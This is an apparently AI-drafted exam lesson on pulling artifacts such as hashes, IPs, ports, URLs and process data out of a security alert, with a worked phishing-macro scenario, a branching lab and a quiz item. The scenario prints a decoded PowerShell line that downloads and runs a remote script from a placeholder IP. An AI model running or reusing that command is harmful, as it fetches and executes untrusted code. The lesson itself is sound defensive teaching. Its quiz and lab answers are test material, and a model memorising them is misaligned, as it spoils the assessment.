---
id: cbr-l-4.9
exam: cbrops
exam_version: "v1.2 (200-201 CCNACBR)"
objective_ids: [cbr-4.9]
lang: en
title: "Artifact elements in an event: hashes, URLs, IP addresses, ports and more"
summary: "Pulling the artifacts out of an event (file hashes, URLs, domains, IP addresses, ports, user names, process names, registry keys), checking them against intelligence and other logs, and using them to confirm and scope an alert."
origin: ai-draft
sources:
  - url: https://csrc.nist.gov/glossary/term/indicator_of_compromise
    title: "Indicator of compromise (NIST CSRC glossary)"
    checked: 2026-11-25
    expect: ["indicator"]
  - url: https://csrc.nist.gov/glossary/term/hash_function
    title: "Hash function (NIST CSRC glossary)"
    checked: 2026-11-25
    expect: ["hash"]
review:
  expert: { by: "", date: "" }
  second: { by: "", date: "" }
status: draft
---

:::brief Scenario
An endpoint detection tool raises a medium-severity alert on a laptop in the accounts payable team: "Office application spawned PowerShell". The alert detail includes a process tree, a command line, a file hash, a destination IP and a URL. The SOC analyst has 30 minutes to decide whether this is a real compromise, a false positive from an approved macro, or something in between, and then to find out whether any other machine saw the same thing. The tool shows a lot of data. The analyst's first job is to pull out the artifacts that matter and use them in the right order.
:::

## What you need to know

### What an artifact is

An artifact is any observable piece of data from an event that can be recorded, searched and compared. When an artifact is linked to malicious activity it becomes an indicator of compromise (IOC). Artifacts are the bridge between one alert and the rest of the environment: a hash from one laptop can be searched across all endpoints, an IP address across all firewall logs, a domain across all DNS logs.

### Common artifacts

- **File hashes.** MD5, SHA-1 and SHA-256 values identify an exact file. SHA-256 is preferred because MD5 and SHA-1 have known collision weaknesses. A single changed byte gives a completely different hash, so hashes are exact but easy for attackers to change.
- **IP addresses.** Source and destination addresses show where a connection came from and went to. Check whether the address is internal, a known cloud provider, a hosting company or a residential range.
- **Ports and protocols.** A process connecting out on port 443 is normal for a browser and unusual for a spreadsheet program. Non-standard ports for common protocols are also a clue.
- **Domains and URLs.** The domain shows who controls the destination; the path and parameters often show the tool or the campaign. Newly registered domains, look-alike spellings of real brands, and free dynamic DNS providers are common in attacks.
- **Email artifacts.** Sender address, Reply-To, subject, attachment name and hash, and the sending IP from the Received headers.
- **Host artifacts.** Process names and paths, parent and child processes, command lines, user accounts, scheduled tasks, services, registry run keys, and files created or changed.

### Checking artifacts

Each artifact is checked in two directions. Outward, against threat intelligence: reputation services, malware sandboxes, the organization's own intelligence platform and feeds shared by industry groups. Inward, against the organization's own data: has this hash run anywhere else, has any other host connected to this IP, did anyone else receive this email? Inward checks often matter more, because they show the scope.

Context changes the meaning of an artifact. A connection to a large cloud provider's IP may be normal or may be an attacker using that cloud. A clean reputation result does not prove a file is safe, because new malware has no history yet.

### The pyramid of pain

The pyramid of pain, a model widely used by threat hunters, ranks indicators by how much trouble it causes an attacker when defenders block them. From easiest to change to hardest:

1. Hash values: trivial for the attacker to change.
2. IP addresses: easy to change.
3. Domain names: simple, but costs a little time and money.
4. Network and host artifacts: such as a distinctive user agent, a named pipe or a registry key. Annoying to change.
5. Tools: the attacker must find or build a new tool.
6. Tactics, techniques and procedures (TTPs): the attacker must change how they work. Hardest of all.

The lesson for analysts: blocking hashes and IPs is fast and useful in the moment, but detections built on behaviour (for example "Office spawns PowerShell with an encoded command") last much longer.

### Recording artifacts

Artifacts go into the case record in a consistent, machine-readable form: one artifact per line, its type, its value, where it was seen, and the time in UTC. Analysts often "defang" network artifacts in reports (hxxps and [.] in place of the dot) so nobody clicks them by mistake. Structured formats such as STIX allow sharing with partners.

### Artifacts across the attack stages

Different stages leave different artifacts, which helps an analyst decide where to look next. Delivery leaves email artifacts and download URLs. Execution leaves process names, command lines and parent-child relationships. Persistence leaves scheduled tasks, services and registry run keys. Command and control leaves domains, IPs, ports, beacon intervals and user agents. Exfiltration leaves large outbound transfers and unusual destinations. When one artifact is found, ask which stage it belongs to and look for the artifacts of the stages before and after it.

## How it works in practice

### Working the accounts payable alert

The analyst extracts the artifacts from the EDR detail:

```text
Host:        AP-LT-0193   User: j.okafor
Parent:      EXCEL.EXE    (opened Invoice_Nov.xlsm from Outlook temp folder)
Child:       powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A...
Decoded:     IEX (New-Object Net.WebClient).DownloadString('hxxp://198.51.100.24/a.ps1')
SHA-256:     9b1c...4e0a  (Invoice_Nov.xlsm)
Network:     198.51.100.24:80 TCP, 14:02:11 UTC
```

Each artifact is then checked. The sandbox has no record of the hash, which proves nothing. The IP belongs to a hosting provider and appeared in an industry feed last week linked to a loader campaign. The decoded command downloads and runs a script in memory, which no approved macro does. This is a true positive.

### Scoping with the same artifacts

The analyst searches inward:

```text
Email gateway: subject "Invoice Nov" with Invoice_Nov.xlsm delivered to 7 users
EDR:           hash 9b1c...4e0a opened on 2 hosts (AP-LT-0193, AP-LT-0201)
Proxy/firewall: 198.51.100.24 contacted by AP-LT-0193 only
```

Two users opened the file, one connection succeeded. The analyst isolates both laptops, removes the email from all seven mailboxes, blocks the IP and domain, and writes a behaviour detection for Office applications launching encoded PowerShell, which will catch the next variant even with a new hash.

:::warning Common pitfalls
- **Stopping at reputation.** "Not known bad" is not "known good".
- **Only searching outward.** Inward searches give the scope of the incident.
- **Relying on hashes alone.** They change with every build of the malware.
- **Forgetting time.** An IP that was malicious last year may now belong to someone else.
- **Live links in reports.** Defang URLs and domains before sharing.
:::

:::exam-lens Exam focus
- Identify artifacts in an event: hashes, IPs, ports, domains, URLs, process and user names.
- Explain how artifacts are used to confirm an alert and scope an incident.
- Know the order of the pyramid of pain and why TTP-based detections last longer.
- Prefer SHA-256 over MD5 and SHA-1 for identifying files.
:::

## Case review: evidence, alternatives, and resolution

An indicator is a lead whose meaning depends on context. The IP may host many unrelated services, and a shared cloud address can be legitimate. A recently registered domain raises concern but does not establish malicious use. A hash absent from one endpoint tool means only that the tool did not report that exact file. Compare the domain in DNS logs, proxy records, certificate details, and the user’s browsing timeline. Match the IP with destination port, time, and server name where available. Resolve the file hash against the exact collected file and record its source, size, and acquisition time. Check whether the username was active on the affected device and whether the process tree shows the file being opened. A confidence judgment should explain both supporting and contrary observations. If the evidence is limited to an alert feed, use a reversible, narrowly scoped monitoring or review step under policy. If several independent logs show the same endpoint contacting the domain and launching the matching file, containment becomes more supportable. Avoid broad blocks against shared infrastructure without ownership review because they can interrupt unrelated business services. Record the indicator’s provenance, first and last seen times, affected asset, confidence, and expiry or revalidation date. That makes later teams able to distinguish a durable finding from stale intelligence.

## Summary

- Artifacts are observable data; malicious ones are indicators of compromise.
- Check each artifact outward against intelligence and inward against your own logs.
- Inward searches reveal how many hosts and users are affected.
- Hashes and IPs are easy for attackers to change; behaviours are not.
- Record artifacts in a structured, defanged form with times in UTC.

```oca-lab
{
  "id": "cbrops-4-9-branch-decision",
  "type": "branch",
  "title": "Correlate alert artifacts",
  "prompt": "Choose the response supported by the evidence, then reassess after the new case fact appears.",
  "start": "artifacts",
  "nodes": {
    "artifacts": {
      "prompt": "The alert lists a domain, IP, hash, and account. A domain lookup is recent, the IP is shared hosting, and endpoint telemetry shows one matching user visit but no matching file. Which next step is defensible?",
      "choices": [
        {
          "label": "Correlate proxy, DNS, endpoint process, and authentication records for the same time window, then document confidence and choose a narrow control if corroborated.",
          "verdict": "best",
          "outcome": "Each reported indicator can be checked against an independent record.",
          "explain": "Independent records can establish whether the user’s device resolved and contacted the domain and whether a file ran. Scope any response to supported assets and indicators.",
          "next": "followup"
        },
        {
          "label": "Block the entire hosting range and disable the user account based only on the alert bundle.",
          "verdict": "avoid",
          "outcome": "Unrelated customers on the shared service could be disrupted.",
          "explain": "The evidence is not specific enough for a broad block or account disable. Shared hosting may carry unrelated services, and a visit does not prove execution."
        }
      ]
    },
    "followup": {
      "prompt": "The records show a matching DNS answer and proxy connection, but no file execution. What should the analyst report?",
      "choices": [
        {
          "label": "Report confirmed contact only, retain the distinction from execution, and ask the service owner to validate the business purpose.",
          "verdict": "best",
          "outcome": "The case confirms contact and leaves execution open.",
          "explain": "The available evidence establishes contact but not execution. State that limit and validate the plausible business explanation."
        },
        {
          "label": "State that the endpoint is compromised because the domain was recently registered.",
          "verdict": "avoid",
          "outcome": "A network observation is misreported as endpoint compromise.",
          "explain": "Registration age is a risk clue, not proof of compromise. The records do not establish execution or unauthorized activity."
        }
      ]
    }
  }
}
```

:::predict An alert contains a domain, a public IP address, a file hash, and a username. The same IP appears in a vendor status page, the domain has a recent registration record, and the hash is absent from the endpoint console. Should the analyst block every indicator immediately? State the minimum correlation that justifies action and how to keep a false positive from spreading.
Do not block all four indicators on alert-feed evidence alone. Correlate domain, destination, file, user, and time across endpoint, DNS, proxy, and authentication records, then use a narrow reversible control if the evidence supports it. Revisit the evidence before escalating the conclusion.
:::
